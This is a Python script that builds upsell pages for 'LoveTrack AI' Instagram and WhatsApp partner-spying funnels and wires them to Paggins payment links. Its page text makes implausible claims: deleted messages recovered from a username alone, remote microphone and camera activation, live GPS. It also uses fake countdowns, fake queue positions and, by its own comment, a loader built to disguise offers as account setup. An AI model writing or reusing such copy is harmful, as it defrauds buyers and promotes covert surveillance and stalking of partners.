                '<div class="ai">Based on the activity data, three patterns stand out: <span class="blur">late-night logins, chats deleted within minutes and one account they</span>\u2026 <b>Unlock to read the full analysis.</b></div>'
                '</div>'
                '</div>'),
            'b1': 'Red-flag and pattern analysis in plain words',
            'b2': 'Predicts their most likely next moves',
            'b3': 'A clear plan for what to do next',
        },
        {  # cu7 — Evidence Report
            'decline': 'No thanks, I don\u2019t need a legal report',
            'icon': '\U0001F4C4', 'title': 'Evidence Report',
            'metadesc': 'Get a timestamped PDF with every finding.',
            'loading_title': 'Preparing report template',
            'step3': 'Compiling findings', 'step4': 'Formatting for legal use', 'step5': 'Ready',
            'unlock_sub': 'As a new member, <b>Evidence Report</b> has been unlocked for your account \u2014 available to add for the next <b>15 minutes</b>.',
            'headline': 'Get a professional evidence report \u2014 ready for a lawyer.',
            'subhead': 'Every finding organized with dates, times and screenshots in a timestamped PDF. Download it, keep it forever, show it to whoever needs to see it.',
            'card_title': 'Screenshots Disappear. This Doesn\u2019t.',
            'card_body': 'A proper evidence file, organized the way a legal professional expects to see it. Timestamped, formatted, and yours to keep.',
            'widget': (
                '<div class="wg">'
                '<div class="wg-title">Report preview</div>'
                '<div class="doc">'
                '<div class="stamp">CONFIDENTIAL</div>'
                '<h4>EVIDENCE REPORT</h4>'
                '<div class="meta">PDF \u00b7 timestamped \u00b7 prepared for you</div>'
                '<div class="ln"><span class="ts">02:14</span><span class="blur">Deleted message recovered \u2014 contact #3</span></div>'
                '<div class="ln"><span class="ts">23:48</span><span class="blur">Recurring address \u2014 4th late-night visit</span></div>'
                '<div class="ln"><span class="ts">01:05</span><span class="blur">Hidden profile match \u2014 active</span></div>'
                '<div class="ln"><span class="ts">\u2014</span><span class="lock">+ every other finding, organized</span></div>'
                '</div>'
                '</div>'),
            'b1': 'Every finding organized with dates and times',
            'b2': 'Professional PDF you download and keep forever',
            'b3': 'Organized the way a lawyer wants to see it',
        },
    ],
}

# ===========================================================================
# INSTAGRAM (Gram Detect) — up1..up7
# ===========================================================================
INSTA_COMMON = {
    'en': {
        'unlock_badge': 'New Service Unlocked',
        'step1': 'Payment confirmed',
        'step2': 'Securing your access',
        'greet_name': '{name}, your purchase is confirmed',
        'greet_target': 'Your report on @{target} is ready',
        'greet_both': '{name}, your report on @{target} is ready',
        'cta': 'Continue \u2192',
    },
}

INSTA_PAGES = {
    'en': [
        {  # up1 — Message Vault (Deleted DM Recovery)
            'decline': 'No thanks, I don\u2019t need to see deleted messages',
            'icon': '\U0001F513', 'title': 'LoveTrack AI - Message Vault',
            'metadesc': 'Recover the Instagram DMs they deleted, including vanish mode.',
            'loading_title': 'Preparing DM recovery',
            'step3': 'Scanning DM traces', 'step4': 'Rebuilding deleted messages', 'step5': 'Ready',
            'unlock_sub': 'As a new member, <b>Deleted DM Recovery</b> has been unlocked for your account \u2014 available to add for the next <b>15 minutes</b>.',
            'headline': 'Exposed: See Every Instagram DM They Deleted (Even From 90 Days Ago)',
            'subhead': 'In just 5 minutes, uncover the deleted texts, photos, and videos they thought were gone forever. Works with only the @username \u2014 no access to their phone needed.',
            'card_title': 'Those Deleted Messages Hold The Truth',
            'card_body': 'Every second counts. Deleted messages contain the answers you need \u2014 but once they\u2019re gone, they\u2019re gone forever. Add MessageSafe to your account now.',
            'widget': (
                '<div class="wg dark">'
                '<div class="wg-title">Recoverable DMs \u00b7 preview</div>'
                '<div class="bub"><span class="blur">are you alone right now?</span><span class="tag">unsent</span></div>'
                '<div class="bub"><span class="blur">delete this chat after you read it</span><span class="tag">deleted \u00b7 3h ago</span></div>'
                '<div class="bub"><span class="blur">sending you something, open it fast</span><span class="tag">vanish mode</span></div>'
                '<div class="bub"><span>&#128247; Photo \u00b7 1 item</span><span class="tag">deleted</span></div>'
                '</div>'),
            'b1': 'Recovers deleted and unsent DMs, including vanish mode',
            'b2': 'Restores deleted photos and voice messages',
            'b3': 'Only the @username \u2014 no access to their phone',
        },
        {  # up2 — 360° Tracker
            'decline': 'No thanks, Instagram alone is enough for me',
            'icon': '\U0001F310', 'title': 'LoveTrack AI - 360 Tracker',
            'metadesc': 'See every social network they use, plus real-time GPS.',
            'loading_title': 'Preparing the cross-platform scan',
            'step3': 'Linking their other apps', 'step4': 'Connecting real-time GPS', 'step5': 'Ready',
            'unlock_sub': 'As a new member, <b>360\u00b0 Tracker</b> has been unlocked for your account \u2014 available to add for the next <b>15 minutes</b>.',
            'headline': 'Instagram Is Only 30% of the Truth. See the Other 70%.',
            'subhead': 'Add TikTok, Snapchat, Facebook and X \u2014 plus real-time GPS \u2014 and see everything they\u2019re doing across every app, in one report.',
            'card_title': 'The Real Conversations Happen Somewhere Else',
            'card_body': 'Most people keep Instagram clean and use other apps for what they want to hide. 360\u00b0 Tracker covers every platform so nothing slips through.',
            'widget': (
                '<div class="wg">'
                '<div class="wg-title">Your coverage right now</div>'
                '<div class="cmp-row" style="margin-top:0"><span>Instagram only</span><b class="wg-val bad">30%</b></div>'
                '<div class="cmp-bar"><i style="width:30%;background:#ef4444"></i></div>'
                '<div class="wg-row"><span>Instagram</span><span class="wg-val good">&#10003; Included</span></div>'
                '<div class="wg-row"><span>TikTok</span>' + LOCK + '</div>'
                '<div class="wg-row"><span>Snapchat</span>' + LOCK + '</div>'
                '<div class="wg-row"><span>Facebook &amp; X</span>' + LOCK + '</div>'
                '<div class="wg-row"><span>Real-time GPS</span>' + LOCK + '</div>'
                '<div class="wg-row hi"><span><b>With 360\u00b0 Tracker</b></span><span class="wg-val good">100% coverage</span></div>'
                '</div>'),
            'b1': 'Monitors TikTok, Snapchat, Facebook and X',
            'b2': 'Real-time GPS location and history',
            'b3': 'Everything in one report \u2014 nothing slips through',
        },
        {  # up3 — VIP Priority Access
            'decline': 'No thanks, I can wait a few days',
            'icon': '\u26A1', 'title': 'LoveTrack AI - VIP Access',
            'metadesc': 'Get your full report in 5 minutes instead of 3 days.',
            'loading_title': 'Checking the delivery queue',
            'step3': 'Measuring queue length', 'step4': 'Reserving a VIP slot', 'step5': 'Ready',
            'unlock_sub': 'As a new member, <b>VIP Priority</b> has been unlocked for your account \u2014 available to add for the next <b>15 minutes</b>.',
            'headline': 'Your Report Is Ready in 5 Minutes \u2014 Not 3 Days.',
            'subhead': 'Standard reports wait in line for up to 72 hours. VIP jumps yours to the front and delivers everything in minutes.',
            'card_title': 'In 3 Days, The Evidence Could Be Gone',
            'card_body': 'Stories vanish. Messages get unsent. Profiles go private. Every hour you wait is another hour they can clean up. VIP members don\u2019t wait.',
            'widget': (
                '<div class="wg">'
                '<div class="wg-title">Delivery time</div>'
                '<div class="cmp-row" style="margin-top:0"><span>Standard queue \u00b7 <span class="wg-val bad" id="qpos">#3,118</span></span><b class="wg-val bad">up to 72h</b></div>'
                '<div class="cmp-bar"><i style="width:100%;background:#ef4444"></i></div>'
                '<div class="cmp-row"><span><b>VIP Priority</b></span><b class="wg-val good">~5 min</b></div>'
                '<div class="cmp-bar"><i style="width:5%;background:var(--green)"></i></div>'
                '</div>'),
            'b1': 'Your full report in about 5 minutes',
            'b2': 'Front of the line on every future search',
            'b3': 'Priority support from our team',
        },
        {  # up4 — Invisible Mode Pro
            'decline': 'No thanks, I’ll risk being seen',
            'icon': '\U0001F47B', 'title': 'LoveTrack AI - Invisible Mode Pro',
            'metadesc': 'View their stories without appearing in their viewer list.',
            'loading_title': 'Activating stealth mode',
            'step3': 'Masking your visits', 'step4': 'Removing viewer traces', 'step5': 'Ready',
            'unlock_sub': 'As a new member, <b>Invisible Mode</b> has been unlocked for your account \u2014 available to add for the next <b>15 minutes</b>.',
            'headline': 'They Can See That You Looked. Unless You\u2019re Invisible.',
            'subhead': 'Instagram shows who viewed a story. One slip and they\u2019ll know you\u2019re watching. Invisible Mode removes you from their viewer list \u2014 permanently.',
            'card_title': 'One View Is All It Takes',
            'card_body': 'If they check their story viewers and see your name, everything changes. Invisible Mode makes sure that never happens.',
            'widget': (
                '<div class="wg">'
                '<div class="wg-title">Their story viewer list</div>'
                '<div class="viewers"><span class="av"></span><span class="av"></span><span class="av"></span><span class="av"></span><span class="you">&#128065; You</span></div>'
                '<div class="wg-row"><span>Without Invisible Mode</span><span class="wg-val bad">You appear</span></div>'
                '<div class="wg-row hi"><span><b>With Invisible Mode</b></span><span class="wg-val good">Never shown</span></div>'
                '</div>'),
            'b1': 'Watch stories and highlights 100% anonymously',
            'b2': 'You never show up in their viewer list',
            'b3': 'No trace, no notification, no suspicion',
        },
        {  # up5 — Live Activity Radar
            'decline': 'No thanks, I don’t need real-time alerts',
            'icon': '\U0001F534', 'title': 'LoveTrack AI - Live Activity Radar',
            'metadesc': 'See what they are doing on Instagram right now.',
            'loading_title': 'Connecting the live radar',
            'step3': 'Opening live activity feed', 'step4': 'Arming instant alerts', 'step5': 'Ready',
            'unlock_sub': 'As a new member, <b>Live Activity Radar</b> has been unlocked for your account \u2014 available to add for the next <b>15 minutes</b>.',
            'headline': 'See What They\u2019re Doing on Instagram Right Now.',
            'subhead': 'Get a live feed of their activity \u2014 when they come online, who they interact with, what they like \u2014 the moment it happens.',
            'card_title': 'Your Report Shows The Past. This Shows Now.',
            'card_body': 'The live feed catches what reports miss \u2014 the 2 AM activity, the deleted-within-seconds messages, the connections they make in real time.',
            'widget': (
                '<div class="wg">'
                '<div class="wg-title">Live activity \u00b7 example</div>'
                '<div class="alert">&#128994;<div><b>Online now</b><span>2:14 AM \u00b7 just now</span></div></div>'
                '<div class="alert">&#10084;\uFE0F<div><b>Liked a photo from <span class="blur">@someone</span></b><span>3 min ago</span></div></div>'
                '<div class="alert">&#128172;<div><b>Active in DMs</b><span>6 min ago</span></div></div>'
                '</div>'),
            'b1': 'Live online and offline status',
            'b2': 'Real-time likes, follows and comments',
            'b3': 'Instant alerts on suspicious activity',
        },
        {  # up6 — Multi-Profile License
            'decline': 'No thanks, one profile is enough',
            'icon': '\U0001F575\uFE0F', 'title': 'LoveTrack AI - Multi-Profile License',
            'metadesc': 'Investigate their secret second account and up to 5 extra profiles.',
            'loading_title': 'Expanding your license',
            'step3': 'Adding profile slots', 'step4': 'Linking to your report', 'step5': 'Ready',
            'unlock_sub': 'As a new member, <b>Multi-Profile License</b> has been unlocked for your account \u2014 available to add for the next <b>15 minutes</b>.',
            'headline': 'What If They Have a Second Account?',
            'subhead': 'Secret accounts are where people hide what they don\u2019t want you to see. Unlock 5 extra profiles and investigate them all in the same report.',
            'card_title': 'The Main Account Is The Clean One',
            'card_body': 'The real activity happens on the account nobody knows about. Add their secret account, their backup, or the person they keep talking to.',
            'widget': (
                '<div class="wg">'
                '<div class="wg-title">Profile slots \u00b7 1 of 6 used</div>'
                '<div class="wg-row"><span>Main account</span><span class="wg-val good">&#10003; In your report</span></div>'
                '<div class="wg-row"><span>Secret account</span>' + LOCK + '</div>'
                '<div class="wg-row"><span>Backup account</span>' + LOCK + '</div>'
                '<div class="wg-row"><span>The person they talk to most</span>' + LOCK + '</div>'
                '<div class="wg-row"><span>2 extra slots</span>' + LOCK + '</div>'
                '<div class="wg-row hi"><span><b>With Multi-Profile</b></span><span class="wg-val good">+5 profiles</span></div>'
                '</div>'),
            'b1': 'Investigate 5 extra profiles in the same report',
            'b2': 'Uncover secret and backup accounts',
            'b3': 'Check the person they keep talking to',
        },
        {  # up7 — AI Behavior Analyst
            'decline': 'No thanks, I’ll figure it out myself',
            'icon': '\U0001F9E0', 'title': 'LoveTrack AI - AI Behavior Analyst',
            'metadesc': 'Let AI read the signs in their behavior and tell you what to do.',
            'loading_title': 'Briefing the AI analyst',
            'step3': 'Reading your report', 'step4': 'Connecting behavior patterns', 'step5': 'Ready',
            'unlock_sub': 'As a new member, <b>AI Behavior Analyst</b> has been unlocked for your account \u2014 available to add for the next <b>15 minutes</b>.',
            'headline': 'Stop Guessing. Let AI Read The Signs For You.',
            'subhead': 'Our AI analyzes their activity patterns, flags the real red flags and predicts what they\u2019re likely to do next \u2014 then tells you exactly how to handle it.',
            'card_title': 'The Signs Are Already In Your Data',
            'card_body': 'Late-night logins, deleted chats, sudden pattern changes \u2014 the AI sees connections a human would miss and explains them in plain words.',
            'widget': (
                '<div class="wg">'
                '<div class="wg-title">Your AI analyst</div>'
                '<div class="chat">'
                '<div class="me">Why do they hide their phone at night?</div>'
                '<div class="ai">Based on the activity in your report, three patterns stand out: <span class="blur">late-night logins, chats deleted within minutes and one account they</span>\u2026 <b>Unlock to read the full analysis.</b></div>'
                '</div>'
                '</div>'),
            'b1': 'Red-flag and pattern analysis in plain words',
            'b2': 'Predicts their most likely next moves',
            'b3': 'A clear plan for what to do next',
        },
    ],
}

# ===========================================================================
# WHATSAPP (Whats Spy) — up1..up7 (guardnest.online)
# ===========================================================================
ZAP_COMMON = {
    'en': {
        'unlock_badge': 'New Service Unlocked',
        'step1': 'Payment confirmed',
        'step2': 'Securing your access',
        'greet_name': '{name}, your purchase is confirmed',
        'greet_target': 'Your report on {target} is ready',
        'greet_both': '{name}, your report on {target} is ready',
        'cta': 'Continue \u2192',
    },
}

ZAP_PAGES = {
    'en': [
        {  # up1 — Message Vault
            'decline': 'No thanks, I don’t need to see deleted messages',
            'icon': '\U0001F513', 'title': 'LoveTrack AI - Message Vault',
            'metadesc': 'Recover the WhatsApp messages they deleted.',
            'loading_title': 'Preparing message recovery',
            'step3': 'Scanning message traces', 'step4': 'Rebuilding deleted chats', 'step5': 'Ready',
            'unlock_sub': 'As a new member, <b>Deleted Message Recovery</b> has been unlocked for your account \u2014 available to add for the next <b>15 minutes</b>.',
            'headline': 'Exposed: See Every WhatsApp Message They Deleted (Even From 90 Days Ago)',
            'subhead': 'In just 5 minutes, uncover the deleted texts, photos, and videos they thought were gone forever. Works with only the phone number \u2014 no access to their phone needed.',
            'card_title': 'Those Deleted Messages Hold The Truth',
            'card_body': 'Every second counts. Deleted messages contain the answers you need \u2014 but once they\u2019re gone, they\u2019re gone forever. Add MessageSafe to your account now.',
            'widget': (
                '<div class="wg dark">'
                '<div class="wg-title">Recoverable messages \u00b7 preview</div>'
                '<div class="bub"><span class="blur">are you alone right now?</span><span class="tag">unsent</span></div>'
                '<div class="bub"><span class="blur">delete this chat after you read it</span><span class="tag">deleted \u00b7 3h ago</span></div>'
                '<div class="bub"><span class="blur">I\u2019ll call you when they\u2019re asleep</span><span class="tag">deleted for everyone</span></div>'
                '<div class="bub"><span>&#128247; Photo \u00b7 1 item</span><span class="tag">deleted</span></div>'
                '</div>'),
            'b1': 'Recovers deleted and unsent WhatsApp messages',
            'b2': 'Restores deleted photos and voice messages',
            'b3': 'Only the phone number \u2014 no access to their phone',
        },
        {  # up2 — 360° Tracker
            'decline': 'No thanks, WhatsApp alone is enough for me',
            'icon': '\U0001F310', 'title': 'LoveTrack AI - 360 Tracker',
            'metadesc': 'See every app they use, plus real-time GPS.',
            'loading_title': 'Preparing the cross-platform scan',
            'step3': 'Linking their other apps', 'step4': 'Connecting real-time GPS', 'step5': 'Ready',
            'unlock_sub': 'As a new member, <b>360\u00b0 Tracker</b> has been unlocked for your account \u2014 available to add for the next <b>15 minutes</b>.',
            'headline': 'WhatsApp Is Only 30% of the Truth. See the Other 70%.',
            'subhead': 'Add Telegram, Instagram, Snapchat and more \u2014 plus real-time GPS \u2014 and see everything they\u2019re doing across every app, in one report.',
            'card_title': 'The Real Conversations Happen Somewhere Else',
            'card_body': 'Most people keep WhatsApp clean and use other apps for what they want to hide. 360\u00b0 Tracker covers every platform so nothing slips through.',
            'widget': (
                '<div class="wg">'
                '<div class="wg-title">Your coverage right now</div>'
                '<div class="cmp-row" style="margin-top:0"><span>WhatsApp only</span><b class="wg-val bad">30%</b></div>'
                '<div class="cmp-bar"><i style="width:30%;background:#ef4444"></i></div>'
                '<div class="wg-row"><span>WhatsApp</span><span class="wg-val good">&#10003; Included</span></div>'
                '<div class="wg-row"><span>Telegram</span>' + LOCK + '</div>'
                '<div class="wg-row"><span>Instagram</span>' + LOCK + '</div>'
                '<div class="wg-row"><span>Snapchat &amp; others</span>' + LOCK + '</div>'
                '<div class="wg-row"><span>Real-time GPS</span>' + LOCK + '</div>'
                '<div class="wg-row hi"><span><b>With 360\u00b0 Tracker</b></span><span class="wg-val good">100% coverage</span></div>'
                '</div>'),
            'b1': 'Monitors Telegram, Instagram, Snapchat and more',
            'b2': 'Real-time GPS location and history',
            'b3': 'Everything in one report \u2014 nothing slips through',
        },
        {  # up3 — VIP Priority Access
            'decline': 'No thanks, I can wait a few days',
            'icon': '\u26A1', 'title': 'LoveTrack AI - VIP Access',
            'metadesc': 'Get your full report in 5 minutes instead of 3 days.',
            'loading_title': 'Checking the delivery queue',
            'step3': 'Measuring queue length', 'step4': 'Reserving a VIP slot', 'step5': 'Ready',
            'unlock_sub': 'As a new member, <b>VIP Priority</b> has been unlocked for your account \u2014 available to add for the next <b>15 minutes</b>.',
            'headline': 'Your Report Is Ready in 5 Minutes \u2014 Not 3 Days.',
            'subhead': 'Standard reports wait in line for up to 72 hours. VIP jumps yours to the front and delivers everything in minutes.',
            'card_title': 'In 3 Days, The Evidence Could Be Gone',
            'card_body': 'Messages get deleted. Status updates vanish. Profiles go silent. Every hour you wait is another hour they can clean up. VIP members don\u2019t wait.',
            'widget': (
                '<div class="wg">'
                '<div class="wg-title">Delivery time</div>'
                '<div class="cmp-row" style="margin-top:0"><span>Standard queue \u00b7 <span class="wg-val bad" id="qpos">#3,118</span></span><b class="wg-val bad">up to 72h</b></div>'
                '<div class="cmp-bar"><i style="width:100%;background:#ef4444"></i></div>'
                '<div class="cmp-row"><span><b>VIP Priority</b></span><b class="wg-val good">~5 min</b></div>'
                '<div class="cmp-bar"><i style="width:5%;background:var(--green)"></i></div>'
                '</div>'),
            'b1': 'Your full report in about 5 minutes',
            'b2': 'Front of the line on every future search',
            'b3': 'Priority support from our team',
        },
        {  # up4 — Invisibility Cloak
            'icon': '\U0001F47B', 'title': 'LoveTrack AI - Invisibility Cloak',
            'metadesc': 'Read their messages without them seeing the blue ticks.',
            'loading_title': 'Activating stealth mode',
            'step3': 'Masking your activity', 'step4': 'Disabling read receipts', 'step5': 'Ready',
            'unlock_sub': 'As a new member, <b>Invisible Mode</b> has been unlocked for your account \u2014 available to add for the next <b>15 minutes</b>.',
            'headline': 'They Can See When You Read Their Messages. Unless You\u2019re Invisible.',
            'subhead': 'Blue ticks, \u201Conline\u201D status, \u201Ctyping\u201D indicator \u2014 WhatsApp tells them everything. Invisible Mode hides all of it.',
            'card_title': 'One Blue Tick Changes Everything',
            'card_body': 'If they see you\u2019re reading their messages at 3 AM, they\u2019ll know you\u2019re watching. Invisible Mode makes sure they never find out.',
            'widget': (
                '<div class="wg">'
                '<div class="wg-title">Your WhatsApp visibility</div>'
                '<div class="wg-row"><span>Blue ticks (read receipts)</span><span class="wg-val bad">Visible</span></div>'
                '<div class="wg-row"><span>\u201COnline\u201D status</span><span class="wg-val bad">Visible</span></div>'
                '<div class="wg-row"><span>\u201CTyping\u201D indicator</span><span class="wg-val bad">Visible</span></div>'
                '<div class="wg-row hi"><span><b>With Invisible Mode</b></span><span class="wg-val good">All hidden</span></div>'
                '</div>'),
            'b1': 'Read every message without blue ticks',
            'b2': 'Your \u201Conline\u201D and \u201Ctyping\u201D are hidden',
            'b3': 'No trace, no notification, no suspicion',
        },
        {  # up5 — Live Room & Camera
            'decline': 'No thanks, I don’t need live access',
            'icon': '\U0001F534', 'title': 'LoveTrack AI - Live Room & Camera',
            'metadesc': 'See and hear what is happening around their phone right now.',
            'loading_title': 'Connecting the live feed',
            'step3': 'Opening live audio feed', 'step4': 'Connecting camera', 'step5': 'Ready',
            'unlock_sub': 'As a new member, <b>Live Room &amp; Camera</b> has been unlocked for your account \u2014 available to add for the next <b>15 minutes</b>.',
            'headline': 'See and Hear What\u2019s Happening Around Their Phone \u2014 Live.',
            'subhead': 'Activate the microphone and camera remotely to see their surroundings in real time. Know exactly where they are and who they\u2019re with.',
            'card_title': 'Your Report Shows Data. This Shows Reality.',
            'card_body': 'Messages can be deleted. Locations can be faked. But the live feed shows what\u2019s actually happening right now \u2014 unedited, unfiltered.',
            'widget': (
                '<div class="wg">'
                '<div class="wg-title">Live feed \u00b7 example</div>'
                '<div class="alert">&#128308;<div><b>Live Room active</b><span>Audio \u00b7 streaming now</span></div></div>'
                '<div class="alert">&#128247;<div><b>Front camera snapshot</b><span>Captured 12s ago</span></div></div>'
                '<div class="alert">&#128205;<div><b>GPS confirmed</b><span>Location matches audio</span></div></div>'
                '</div>'),
            'b1': 'Remote microphone activation',
            'b2': 'Front and rear camera snapshots',
            'b3': 'GPS confirmation with every feed',
        },
        {  # up6 — Multi-Device License
            'decline': 'No thanks, one device is enough',
            'icon': '\U0001F575\uFE0F', 'title': 'LoveTrack AI - Multi-Device License',
            'metadesc': 'Monitor up to 3 devices with a single license.',
            'loading_title': 'Expanding your license',
            'step3': 'Adding device slots', 'step4': 'Linking to your account', 'step5': 'Ready',
            'unlock_sub': 'As a new member, <b>Multi-Device License</b> has been unlocked for your account \u2014 available to add for the next <b>15 minutes</b>.',
            'headline': 'What If They Have a Second Phone?',
            'subhead': 'A burner phone, a work phone, a tablet \u2014 people use multiple devices to hide conversations. Monitor up to 3 devices with a single license.',
            'card_title': 'The Clean Phone Is Never The Only Phone',
            'card_body': 'The phone they show you is the one with nothing on it. Add their other devices and see the conversations they thought were safe.',
            'widget': (
                '<div class="wg">'
                '<div class="wg-title">Device slots \u00b7 1 of 3 used</div>'
                '<div class="wg-row"><span>Primary phone</span><span class="wg-val good">&#10003; Monitored</span></div>'
                '<div class="wg-row"><span>Second phone</span>' + LOCK + '</div>'
                '<div class="wg-row"><span>Tablet / backup</span>' + LOCK + '</div>'
                '<div class="wg-row hi"><span><b>With Multi-Device</b></span><span class="wg-val good">3 devices</span></div>'
                '</div>'),
            'b1': 'Monitor up to 3 devices at once',
            'b2': 'Add or swap devices anytime',
            'b3': 'Covers phones, tablets and backup devices',
        },
        {  # up7 — AI Behavior Analyst
            'icon': '\U0001F9E0', 'title': 'LoveTrack AI - Behavior Analyst',
            'metadesc': 'Let AI analyze their behavior and tell you what to do.',
            'loading_title': 'Briefing the AI analyst',
            'step3': 'Reading your data', 'step4': 'Connecting behavior patterns', 'step5': 'Ready',
            'unlock_sub': 'As a new member, <b>AI Behavior Analyst</b> has been unlocked for your account \u2014 available to add for the next <b>15 minutes</b>.',
            'headline': 'Stop Guessing. Let AI Read The Signs For You.',
            'subhead': 'Our AI analyzes their activity patterns, flags the real red flags and predicts what they\u2019re likely to do next \u2014 then tells you exactly how to handle it.',
            'card_title': 'The Signs Are Already In Your Data',
            'card_body': 'Late-night activity, deleted chats, sudden pattern changes \u2014 the AI sees connections a human would miss and explains them in plain words.',
            'widget': (
                '<div class="wg">'
                '<div class="wg-title">Your AI analyst</div>'
                '<div class="chat">'
                '<div class="me">Why are they online at 3 AM every night?</div>'
                '<div class="ai">Based on the activity data, three patterns stand out: <span class="blur">late-night logins, chats deleted within minutes and one contact they</span>\u2026 <b>Unlock to read the full analysis.</b></div>'
                '</div>'
                '</div>'),
            'b1': 'Red-flag and pattern analysis in plain words',
            'b2': 'Predicts their most likely next moves',
            'b3': 'A clear plan for what to do next',
        },
    ],
}

# ===========================================================================
# Links do Paggins por etapa
# ===========================================================================
def _pg(offer, product):
    # Paggins exige que ACEITE e RECUSA passem pela API dele (api.paggins.com),
    # com os params da URL repassados (cookie de sessão/pedido). Só assim o funil
    # do Paggins avança pro próximo step. Recusa aponta pro MESMO offer /decline
    # (confirmado: mesmo offer id, só muda /accept→/decline).
    return {
        'accept': f'https://api.paggins.com/offers/{offer}/accept?offerProductId={product}',
        'decline': f'https://api.paggins.com/offers/{offer}/decline',
    }

INSTA_LINKS = {
    1: _pg('95e1440a-e130-4a64-a0b1-173cab0e0d92', '7c5a4e59-2541-4d12-b5b5-484fb00dd1b5'),
    2: _pg('7e68436c-cb69-479c-93fd-3f27e4268532', '95894657-dc33-4c0f-a0e4-8afe63f5c4ef'),
    3: _pg('b58ce0ed-adeb-4add-b99a-64ee03ba2319', '6b5dc238-d8c9-4599-8881-a57d64652932'),
    4: _pg('bac969cf-c4e0-4e23-a7dd-27dbf09d177c', '94691f48-1af3-4479-82a9-765cbf623c14'),
    5: _pg('a61969d7-ec42-49a7-a760-e3a3915cb702', 'ac15405f-3c27-40ea-91b8-2ef614cdf643'),
    6: _pg('811a12c8-7f85-455f-a730-d0dff1dd5502', 'a145c149-a27b-4720-a552-75be593e79b6'),
    7: _pg('e1562d68-7ecd-4e6c-bcfb-6c914a3777d1', '7bdaf0d5-4298-409b-b8c3-bae5499257e7'),
}

ZAP_LINKS = {
    1: _pg('b95d05f5-9668-437d-aecf-2516594e2d0c', '9a45befb-e3fa-429d-9135-371cf2decfe8'),
    2: _pg('daeb433b-f3ef-4ab5-9c28-c392f0f6fd21', '7b16ef6d-a1d6-4ff8-ae8b-d3885e66326d'),
    3: _pg('7ac5a8b4-0ff1-445a-9c4d-608895bb421d', '84b4e35a-15b1-4283-858c-1feac0f25249'),
    4: _pg('6bf8fbe3-bbf8-406d-b15e-666a0313bca7', 'b795e314-5715-4846-82b4-445e0125f96e'),
    5: _pg('27c8d5e4-c799-4925-a745-9c156121d992', 'd98700ac-1dfb-41fc-889c-e1cc1d146fb5'),
    6: _pg('88d3ad97-5d63-48b5-aa14-400b528a01a5', '67857dba-a7b7-4380-add8-e6e26323fdeb'),
    7: _pg('fda81bb7-6c08-4baa-b611-75bf623b5e69', 'd5a7ed54-ff9f-4c72-bf89-094d11114dfd'),
}

CREDITS_LINKS = {
    1: _pg('24a48139-2530-4153-abb9-0e2f3aa33f21', '88860a3f-3e78-47cb-93e1-26b8c843d1b8'),
    2: _pg('b1adc04a-f05b-4728-b3cc-58c19fc1c41e', '49ff1f9a-60c5-448a-a7a0-b00515b15239'),
    3: _pg('d6fc7c8d-28f2-4dcd-b511-b420df179825', '76170fb3-07b7-4cb2-a827-4a4bb4f36a10'),
    4: _pg('850f507c-4234-4dce-b603-c462673d53ac', '94be223a-6220-4396-8831-bd1aceb0e052'),
    5: _pg('334bfbab-a28f-4585-8888-341b767205c3', 'd6eefff8-41b8-4c5c-9ae0-409a4b30f561'),
    6: _pg('a0bdde3b-2082-4e41-8069-5bd20a6e60e7', '867e9dbb-53f4-470b-9cde-cfa5eede2451'),
    7: _pg('ac436954-f3e9-45e0-875f-7f5217048032', 'd4339f12-7880-4454-990d-3e2e7de89938'),
}

# ===========================================================================
# Config por funil
# ===========================================================================
FUNNELS = {
    'credits': {
        'dir': lambda lang: os.path.join(PUBLIC, 'credits', lang, 'upsell'),
        'step': 'cu', 'brand': 'LoveTrack AI', 'track_v': '3.2',
        'common': CREDITS_COMMON, 'pages': CREDITS_PAGES, 'links': CREDITS_LINKS,
        'head': lambda lang, n: UTMIFY,
    },
    'insta': {
        'dir': lambda lang: os.path.join(PUBLIC, 'insta-stalker', lang, 'upsell'),
        'step': 'up', 'brand': 'LoveTrack AI', 'track_v': '3.0',
        'common': INSTA_COMMON, 'pages': INSTA_PAGES, 'links': INSTA_LINKS,
        'head': lambda lang, n: UTMIFY + open(os.path.join(HERE, 'partials', f'insta-{lang}', f'up{n}.head.html'),
                                     encoding='utf-8').read(),
    },
    'zap': {
        'dir': lambda lang: os.path.join(REPO, 'perfectpay', 'ingles', 'upsell'),
        'step': 'up', 'brand': 'LoveTrack AI', 'track_v': '3.0',
        'common': ZAP_COMMON, 'pages': ZAP_PAGES, 'links': ZAP_LINKS,
        'head': lambda lang, n: UTMIFY + open(os.path.join(HERE, 'partials', f'zap-{lang}', f'up{n}.head.html'),
                                     encoding='utf-8').read(),
    },
}


def build(funnel, lang):
    cfg = FUNNELS[funnel]
    pages = cfg['pages'][lang]
    for n, page in enumerate(pages, start=1):
        data = dict(cfg['common'][lang])
        data.update(page)
        nxt = f"../{cfg['step']}{n + 1}/" if n < len(pages) else '../thankyou/'
        links = cfg['links'].get(n, {})
        data.update({
            'lang': lang,
            'check': CHECK,
            'brand': cfg['brand'],
            'track_v': cfg['track_v'],
            'head_extra': cfg['head'](lang, n),
            'accept': links.get('accept', nxt),
            # Recusa via Paggins (/decline) — avança o funil do Paggins pro
            # próximo step. Fallback pro caminho local só se não houver offer.
            'decline_url': links.get('decline', nxt),
            'decline': data.get('decline', 'No thanks, skip this'),
            'step_id': f"{cfg['step']}{n}",
            # Loader "Setting Up Your Account": 5 etapas genéricas de ativação —
            # o upsell parece configuração de conta, não oferta.
            'step1': 'Confirming your payment',
            'step2': f"Activating your {cfg['brand']} license",
            'step3': 'Connecting to secure servers',
            'step4': 'Loading monitoring dashboard',
            'step5': 'Scanning available services',
        })
        out_dir = os.path.join(cfg['dir'](lang), f"{cfg['step']}{n}")
        os.makedirs(out_dir, exist_ok=True)
        with open(os.path.join(out_dir, 'index.html'), 'w', encoding='utf-8') as fh:
            fh.write(PAGE.substitute(data))
        print(f"{funnel}/{lang}/{cfg['step']}{n}: {page['title']}")


if __name__ == '__main__':
    if len(sys.argv) < 3 or sys.argv[1] not in FUNNELS:
        sys.exit('uso: build_upsells.py <credits|insta|zap> <lang>')
    build(sys.argv[1], sys.argv[2])
